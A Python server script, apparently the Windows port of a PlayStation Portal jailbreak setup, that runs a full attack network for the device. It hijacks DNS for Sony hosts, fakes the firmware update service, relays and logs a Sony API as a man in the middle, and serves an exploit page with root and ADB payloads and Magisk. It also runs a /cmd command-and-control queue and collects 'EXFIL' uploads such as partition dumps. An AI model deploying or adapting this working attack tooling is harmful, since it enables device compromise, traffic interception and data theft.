#!/usr/bin/env python3
r"""
pspp_server.py — Windows port of the psportal-root ESP32 appliance.

One process provides the whole fake network for the Portal:
  UDP :53   DNS — every A query -> gateway IP (like dns_server.c)
  UDP :123  SNTP — replies with real current time (better than the ESP32's
            fixed epoch; the Portal's network screens stall without an answer)
  TCP :80   HTTP dispatcher (http_server.c port)
  TCP :443  HTTPS dispatcher, certs/server.pem chain + leaf key
            (eMudhra intermediate -> emSign ECC Root CA - G3, trusted by Portal)

Dispatch mirrors http_server.c:
  dwc.dl.playstation.net              -> JWT on /info.json, else 403
  telemetry-web.api.playstation.com   -> 200 {"status":"OK"}
  ca.account.sony.com                 -> 400 invalid_grant
  connectivitycheck.* / generate_204  -> 204
  <gateway ip>                        -> plaintext status page
  www.playstation.com                 -> exploit page + assets (serve_www/)
  anything else                       -> 204

Usage:
  python pspp_server.py --root .. [--gw 192.168.137.1] [--dns-bind 192.168.137.2]
"""

import argparse, http.client, http.server, os, socket, socketserver, ssl, struct, sys, threading, time
from urllib.parse import urlparse, parse_qs, unquote

# ANSI colours for the windowed console (VT processing enabled on Windows Terminal / PS7)
os.system("")
C = {"dim": "\033[2m", "fetch": "\033[36m", "report": "\033[33m",
     "good": "\033[92m", "bad": "\033[91m", "exfil": "\033[95m",
     "update": "\033[96m", "reset": "\033[0m"}

def _dec(v, n=300):
    """URL-decode + trim a report param for display."""
    s = unquote(str(v)).replace("\n", " | ")
    return s[:n] + ("…" if len(s) > n else "")

def hlog(tag, msg, color="report"):
    """Human-readable event line: [HH:MM:SS] [TAG    ] message"""
    print(f"{C['dim']}[{time.strftime('%H:%M:%S')}]{C['reset']} "
          f"{C.get(color, '')}{tag:<8}{C['reset']} {msg}", flush=True)

PROBE_HOSTS = {
    "connectivitycheck.gstatic.com",
    "connectivitycheck.android.com",
    "connectivitycheck.gstatic.cn",
    "clients3.google.com",
}
# Hosts our cert covers / our dispatcher fakes. Everything else in DNS
# forwards upstream so the Portal sees REAL internet (selective mode).
INTERCEPT_HOSTS = {
    "dwc.dl.playstation.net",
    "www.playstation.com",
    "feature.api.playstation.com",
}
# Intercepted but proxied to the REAL upstream (response logged, passed through)
MITM_HOSTS = {"feature.api.playstation.com"}
CHEAP_PATHS = {"/_beacon", "/_hb", "/_report", "/favicon.ico"}
ASSET_SUFFIXES = (".js", ".css", ".json", ".wasm", ".png", ".webp", ".svg", ".txt")
TELEMETRY_OK = b'{"status":"OK"}'
CMD_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cmd_queue.txt")
SSO_REFUSED = (b'{"error":"invalid_grant","error_description":"Invalid refresh '
               b'token","error_code":4159,"error_uri":"https://auth.api.'
               b'sonyentertainmentnetwork.com/openapi/docs"}')

def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)

# ---------------------------------------------------------------- DNS :53 --
def dns_qname_qtype(pkt):
    i = 12
    labels = []
    while i < len(pkt):
        l = pkt[i]
        if l == 0:
            i += 1
            break
        if l & 0xC0:
            return None, -1
        labels.append(pkt[i + 1:i + 1 + l].decode(errors="replace").lower())
        i += 1 + l
    if i + 4 > len(pkt):
        return None, -1
    return ".".join(labels), (pkt[i] << 8) | pkt[i + 1]

def dns_reply(pkt, gw_bytes):
    qtype = (pkt[-2] << 8) | 0  # placeholder, real parse below
    name, qt = dns_qname_qtype(pkt)
    if name is None:
        return None, None
    resp = bytearray()
    resp += pkt[:2]                       # ID
    resp += bytes([(pkt[2] & 0x01) | 0x80, 0x80])  # QR + RD echo + RA, NOERROR
    resp += b"\x00\x01"                    # QDCOUNT
    answers = 1 if qt == 1 else 0
    resp += bytes([0, answers, 0, 0, 0, 0])
    # echo question verbatim
    i = 12
    while pkt[i] != 0:
        i += 1 + pkt[i]
    qend = i + 1 + 4
    resp += pkt[12:qend]
    if answers:
        resp += b"\xc0\x0c"                # name ptr
        resp += b"\x00\x01\x00\x01"        # A IN
        resp += b"\x00\x00\x01\x2c"        # TTL 300
        resp += b"\x00\x04" + gw_bytes
    return bytes(resp), name

def os_resolve(pkt, name):
    """Answer via the OS resolver (getaddrinfo) — works on networks where
    raw UDP:53 upstream is filtered. Synthesizes A/AAAA records."""
    name, qt = dns_qname_qtype(pkt)
    if name is None or name.endswith(".local") or name.endswith(".mshome.net") \
            or name.endswith(".in-addr.arpa"):
        # don't wait on resolver timeouts for junk names
        resp = bytearray(pkt[:2])
        resp += bytes([(pkt[2] & 0x01) | 0x80, 0x83])  # QR + NXDOMAIN
        resp += b"\x00\x01\x00\x00\x00\x00\x00\x00"
        i = 12
        while pkt[i] != 0:
            i += 1 + pkt[i]
        resp += pkt[12:i + 5]
        return bytes(resp)

    addrs = []
    fam = socket.AF_INET if qt == 1 else socket.AF_INET6 if qt == 28 else 0
    if fam:
        try:
            for r in socket.getaddrinfo(name, None, fam, socket.SOCK_STREAM):
                addrs.append(r[4][0])
        except Exception:
            pass
    addrs = list(dict.fromkeys(addrs))[:4]
    os_resolve.last_addrs = addrs

    resp = bytearray()
    resp += pkt[:2]
    resp += bytes([(pkt[2] & 0x01) | 0x80, 0x80 if addrs else 0x83])
    resp += b"\x00\x01"
    resp += bytes([0, len(addrs), 0, 0, 0, 0])
    i = 12
    while pkt[i] != 0:
        i += 1 + pkt[i]
    resp += pkt[12:i + 5]
    for a in addrs:
        resp += b"\xc0\x0c"
        if qt == 1:
            resp += b"\x00\x01\x00\x01\x00\x00\x01\x2c\x00\x04"
            resp += socket.inet_aton(a)
        else:
            resp += b"\x00\x1c\x00\x01\x00\x00\x01\x2c\x00\x10"
            resp += socket.inet_pton(socket.AF_INET6, a)
    return bytes(resp)


def run_dns(bind_ip, gw_ip, upstream, redirect_all):
    gw = socket.inet_aton(gw_ip)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # no SO_REUSEADDR - on Windows it lets svchost/ICS double-bind :53
    for _try in range(60):
        try:
            s.bind((bind_ip, 53))
            break
        except OSError:
            if _try == 0:
                hlog("DNS", f"{bind_ip}:53 not up yet - retrying", "dim")
            time.sleep(2)
    else:
        hlog("DNS", f"{bind_ip}:53 bind failed permanently", "inj")
        return
    up = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    up.settimeout(4)
    mode = "ALL" if redirect_all else "selective"
    hlog("DNS", f"{bind_ip}:53 mode={mode} -> {gw_ip} upstream={upstream}", "fetch")
    while True:
        try:
            pkt, peer = s.recvfrom(512)
        except Exception:
            continue
        name, _ = dns_qname_qtype(pkt)
        hit = redirect_all or (name is not None and any(
            name == h or name.endswith("." + h) for h in INTERCEPT_HOSTS))
        if hit:
            resp, _ = dns_reply(pkt, gw)
            if resp:
                s.sendto(resp, peer)
                hlog("DNS", f"{name or '?'} -> {gw_ip} ({peer[0]})", "dim")
                try:
                    with open(os.path.join(os.path.dirname(__file__), "polling.log"), "a") as _pl:
                        _pl.write(f"{time.strftime('%H:%M:%S')} {peer[0]} {name} -> {gw_ip} [INTERCEPT]\n")
                except Exception:
                    pass
            continue
        # passthrough via the OS resolver — raw UDP:53 upstreams are dead on
        # this network (Comcast blocks/filter; OS uses IPv6 DNS/DoH instead)
        try:
            resp = os_resolve(pkt, name)
            if resp:
                s.sendto(resp, peer)
                addrs = getattr(os_resolve, 'last_addrs', [])
                hlog("DNS", f"{name or '?'} -> {','.join(addrs) or 'NX'} ({peer[0]})", "dim")
                try:
                    with open(os.path.join(os.path.dirname(__file__), "polling.log"), "a") as _pl:
                        _pl.write(f"{time.strftime('%H:%M:%S')} {peer[0]} {name} -> {','.join(addrs) or 'NX'}\n")
                except Exception:
                    pass
        except Exception:
            continue

# ---------------------------------------------------------------- NTP :123 -
NTP_EPOCH_1900 = 2208988800  # seconds 1900->1970

def run_ntp(bind_ip):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((bind_ip, 123))
    hlog("NTP", f"{bind_ip}:123 SNTP live", "fetch")
    while True:
        try:
            req, peer = s.recvfrom(512)
        except Exception:
            continue
        if len(req) < 48 or (req[0] & 0x07) != 3:
            continue
        now = int(time.time()) + NTP_EPOCH_1900
        resp = bytearray(48)
        resp[0] = 0x24          # LI=0 VN=4 mode=4
        resp[1] = 2             # stratum
        resp[2] = req[2]
        resp[3] = 0xDA
        struct.pack_into(">I", resp, 8, 100)
        struct.pack_into(">I", resp, 16, now)
        resp[32:36] = req[40:44]            # originate = client transmit
        struct.pack_into(">I", resp, 36, now)
        struct.pack_into(">I", resp, 40, now)
        s.sendto(bytes(resp), peer)
        hlog("NTP", f"reply -> {peer[0]}", "dim")

# ------------------------------------------------------------- HTTP/HTTPS --
def make_handler(www_dir, jwt_bytes, gw_ip, pup_file=None):
    page_files = {
        "/":                      ("index.html", "text/html; charset=utf-8"),
        "/v8prim.js":             ("v8prim.js", "application/javascript; charset=utf-8"),
        "/root_adb_payload.js":   ("root_adb_payload.js", "application/javascript; charset=utf-8"),
        "/root_adb.js":           ("root_adb.js", "application/javascript; charset=utf-8"),
        "/root_ui.js":            ("root_ui.js", "application/javascript; charset=utf-8"),
        "/pfp.apk":               ("pfp.apk", "application/vnd.android.package-archive"),
        "/magisk":                ("magisk", "application/octet-stream"),
    }

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def _host(self):
            h = self.headers.get("Host", "").lower().rstrip(".")
            return h.split(":")[0] if not h.startswith("[") else h

        def _path(self):
            p = self.path.split("?")[0].split("#")[0]
            return p or "/"

        def _send(self, code, body=b"", ctype=None, extra=None):
            self.send_response(code)
            if ctype:
                self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store, max-age=0")
            if extra:
                for k, v in extra.items():
                    self.send_header(k, v)
            self.end_headers()
            if self.command != "HEAD" and body:
                self.wfile.write(body)

        def _drain(self):
            try:
                n = int(self.headers.get("Content-Length", "0"))
            except ValueError:
                return
            while n > 0:
                chunk = self.rfile.read(min(n, 4096))
                if not chunk:
                    break
                n -= len(chunk)

        def _dispatch(self):
            host, path = self._host(), self._path()
            with open(os.path.join(os.path.dirname(__file__), "access.log"), "a") as _al:
                _al.write(f"{time.strftime('%H:%M:%S')} {self.client_address[0]} {self.command} {host}{self.path}\n")

            if path == "/cmd":
                if self.command == "GET":
                    cmd = ""
                    try:
                        if os.path.exists(CMD_FILE):
                            with open(CMD_FILE, "r") as f:
                                lines = f.readlines()
                            if lines:
                                cmd = lines[0].strip()
                                with open(CMD_FILE, "w") as f:
                                    f.writelines(lines[1:])
                    except Exception:
                        pass
                    self._send(200, cmd.encode(), "text/plain")
                    if cmd:
                        hlog("CMD-OUT", _dec(cmd), "fetch")
                else:
                    n = int(self.headers.get("Content-Length", "0") or 0)
                    body = self.rfile.read(n) if n else b""
                    hlog("CMD-IN", f"{len(body)}B :: {_dec(body.decode('utf-8','replace'))}", "exfil")
                    try:
                        open(os.path.join(os.path.dirname(__file__), "cmd_output.txt"), "ab").write(body + b"\n---\n")
                    except Exception:
                        pass
                    self._send(200)
                return

            if path.startswith("/rb") or path.startswith("/ua"):
                n = int(self.headers.get("Content-Length", "0") or 0)
                body = self.rfile.read(n) if n else b""
                # ?f=<tag> routes the body to exfil_<tag>.bin (partition dumps etc.)
                fq = parse_qs(urlparse(self.path).query).get("f", [""])[0]
                fq = "".join(c for c in fq if c.isalnum() or c in "-_")
                fname = "exfil_" + (fq or path.strip("/").replace("/", "_")) + ".bin"
                preview = body.decode("utf-8", "replace").strip().splitlines()
                head = preview[0][:200] if preview else "(empty)"
                tail = preview[-1][:200] if len(preview) > 1 else ""
                hlog("EXFIL", f"{fname} {len(body)}B :: {head}" + (f" … {tail}" if tail else ""), "exfil")
                try:
                    open(os.path.join(os.path.dirname(__file__), fname), "ab").write(body)
                except Exception:
                    pass
                self._send(200)
                return

            if path.startswith("/mk/"):
                fname = path[4:]
                if "/" in fname or ".." in fname:
                    self._send(403)
                    return
                tools_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "tools")
                fpath = os.path.join(tools_dir, fname)
                if not os.path.isfile(fpath):
                    hlog("MK", f"{fname} -> 404", "bad")
                    self._send(404)
                    return
                data = open(fpath, "rb").read()
                hlog("MK", f"{fname} -> {len(data)}B", "fetch")
                self._send(200, data, "application/octet-stream")
                return

            if host == "dwc.dl.playstation.net":
                if path.endswith("/info.json"):
                    hlog("UPDATE", "update-check -> serving manifest JWT", "update")
                    self._send(200, jwt_bytes, "application/json")
                elif path.endswith(".pup"):
                    pup_path = pup_file
                    if pup_path and os.path.isfile(pup_path):
                        fsize = os.path.getsize(pup_path)
                        hlog("UPDATE", f"PUP download -> serving {pup_path} ({fsize/1e6:.0f}MB)", "good")
                        self.send_response(200)
                        self.send_header("Content-Type", "application/octet-stream")
                        self.send_header("Content-Length", str(fsize))
                        self.end_headers()
                        with open(pup_path, "rb") as pf:
                            while True:
                                chunk = pf.read(65536)
                                if not chunk:
                                    break
                                self.wfile.write(chunk)
                    else:
                        hlog("UPDATE", f"PUP requested but not configured ({pup_path})", "bad")
                        self._send(404)
                else:
                    hlog("UPDATE", f"unexpected dwc path {path} -> 403", "dim")
                    self._send(403)
                return

            if host == "telemetry-web.api.playstation.com":
                self._drain()
                self._send(200, TELEMETRY_OK, "application/json")
                return

            if host == "ca.account.sony.com":
                self._drain()
                hlog("AUTH", "SSO -> 400 invalid_grant", "dim")
                self._send(400, SSO_REFUSED, "application/json")
                return

            if host in MITM_HOSTS:
                n = int(self.headers.get("Content-Length", "0") or 0)
                body = self.rfile.read(n) if n else b""
                try:
                    hdrs = {k: v for k, v in self.headers.items()
                            if k.lower() not in ("host", "content-length",
                                                 "connection", "keep-alive",
                                                 "proxy-authenticate",
                                                 "proxy-authorization", "te",
                                                 "trailer", "transfer-encoding",
                                                 "upgrade",
                                                 # force a full 200 — drop the
                                                 # client's cache validators
                                                 "if-none-match",
                                                 "if-modified-since")}
                    conn = http.client.HTTPSConnection(host, 443, timeout=15)
                    conn.request(self.command, self.path, body=body or None, headers=hdrs)
                    resp = conn.getresponse()
                    rbody = resp.read()
                    hlog("MITM", f"{self.command} {self.path} -> {resp.status} {len(rbody)}B", "update")
                    logf = os.path.join(os.path.dirname(__file__), "feature_api.log")
                    with open(logf, "ab") as _fl:
                        _fl.write(f"=== {time.strftime('%H:%M:%S')} {self.command} {self.path} -> {resp.status} ===\n".encode())
                        _fl.write(rbody + b"\n")
                    preview = rbody[:400].decode("utf-8", "replace")
                    hlog("MITM", preview, "dim")
                    self.send_response(resp.status)
                    for k, v in resp.getheaders():
                        if k.lower() in ("content-length", "transfer-encoding",
                                         "connection", "keep-alive", "upgrade"):
                            continue
                        self.send_header(k, v)
                    self.send_header("Content-Length", str(len(rbody)))
                    self.end_headers()
                    if self.command != "HEAD":
                        self.wfile.write(rbody)
                    conn.close()
                except Exception as e:
                    hlog("MITM", f"{host} proxy fail: {e}", "bad")
                    self._send(502)
                return

            if host in PROBE_HOSTS:
                self._send(204)
                return

            if host == gw_ip:
                body = (f"PS Portal jailbreak (Windows)\n"
                        f"Serving www.playstation.com exploit assets\n"
                        f"ADB: connect <portal-ip>:5555 after Jailbreak\n").encode()
                self._send(200, body, "text/plain; charset=utf-8")
                return

            if host == "www.playstation.com":
                if path in CHEAP_PATHS or path.startswith("/_report"):
                    q = parse_qs(urlparse(self.path).query)
                    body = self.rfile.read(int(self.headers.get("Content-Length", "0") or 0)) if self.command == "POST" else b""
                    t, m = q.get("t", ["?"])[0], q.get("m", [""])[0]
                    if t.startswith("raw.inj."):
                        # collapse injection noise: only the patched line per block
                        if "patched" in m:
                            seg = t.replace("raw.inj.", "")
                            hlog("INJECT", f"{seg} {_dec(m, 120)}", "dim")
                    elif t == "raw.verdict":
                        hlog("VERDICT", _dec(m, 400),
                             "good" if "SHELL_OK" in m or "ok=true" in m else "bad")
                    elif t.startswith("raw.root."):
                        tag = t.replace("raw.root.", "ROOT-").upper()
                        hlog(tag, _dec(m, 300), "good" if "ok" in m else "report")
                    elif t.startswith("v8prim"):
                        hlog("V8PRIM", _dec(m, 200), "fetch")
                    else:
                        hlog("REPORT", f"t={t} :: {_dec(m, 300)}", "report")
                    self._send(204)
                    return
                fn = page_files.get(path)
                if fn is None:
                    if path.endswith(ASSET_SUFFIXES):
                        self._send(404)
                        return
                    fn = page_files["/"]
                fpath = os.path.join(www_dir, fn[0])
                if not os.path.exists(fpath):
                    hlog("ASSET", f"{path} -> 404", "bad")
                    self._send(404)
                    return
                data = open(fpath, "rb").read()
                if fn[0] == "index.html":
                    data = data.replace(b"{{CLIENT}}",
                                        self.client_address[0].encode())
                hlog("ASSET", f"{path} -> {fn[0]} ({len(data)/1024:.0f}KB)", "fetch")
                self._send(200, data, fn[1])
                return

            if path.startswith("/generate_204") or path.startswith("/gen_204"):
                self._send(204)
                return

            self._send(204)

        do_GET = do_HEAD = do_POST = do_PUT = do_DELETE = _dispatch

        def log_message(self, *a):
            pass

    return H

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--root", default=os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    ap.add_argument("--gw", default="192.168.137.1", help="IP DNS answers point to (hotspot gateway)")
    ap.add_argument("--dns-bind", default="0.0.0.0")
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--no-dns", action="store_true")
    ap.add_argument("--no-ntp", action="store_true")
    ap.add_argument("--upstream", default="75.75.75.75")
    ap.add_argument("--all", action="store_true",
                    help="answer every A query with --gw (isolated mode)")
    ap.add_argument("--pup", default=None, help="PUP file to serve for firmware downloads")
    args = ap.parse_args()

    www_dir = os.path.join(args.root, "serve_www")
    jwt_path = os.path.join(args.root, "payloads", "info.json.jwt")
    cert_path = os.path.join(args.root, "certs", "server.pem")
    key_path = os.path.join(args.root, "certs", "leaf_key.pem")

    jwt_bytes = open(jwt_path, "rb").read()
    hlog("BOOT", f"www={www_dir} jwt={len(jwt_bytes)}B cert={cert_path}", "fetch")

    if not args.no_dns:
        for bip in args.dns_bind.split(","):
            threading.Thread(target=run_dns,
                             args=(bip.strip(), args.gw, args.upstream, args.all),
                             daemon=True).start()
    if not args.no_ntp:
        threading.Thread(target=run_ntp, args=(args.bind,), daemon=True).start()

    if args.pup:
        hlog("BOOT", f"PUP={args.pup} ({os.path.getsize(args.pup)/1e6:.0f}MB)", "fetch")
    handler = make_handler(www_dir, jwt_bytes, args.gw, pup_file=args.pup)

    httpd = socketserver.ThreadingTCPServer((args.bind, 80), handler)
    httpd.allow_reuse_address = True
    httpd.daemon_threads = True
    hlog("HTTP", f"{args.bind}:80", "fetch")

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert_path, key_path)
    raw = socketserver.ThreadingTCPServer((args.bind, 443), handler)
    raw.allow_reuse_address = True
    raw.daemon_threads = True
    raw.socket = ctx.wrap_socket(raw.socket, server_side=True)
    threading.Thread(target=raw.serve_forever, daemon=True).start()
    hlog("HTTPS", f"{args.bind}:443 (chain -> emSign ECC Root CA - G3)", "fetch")

    httpd.serve_forever()

if __name__ == "__main__":
    main()
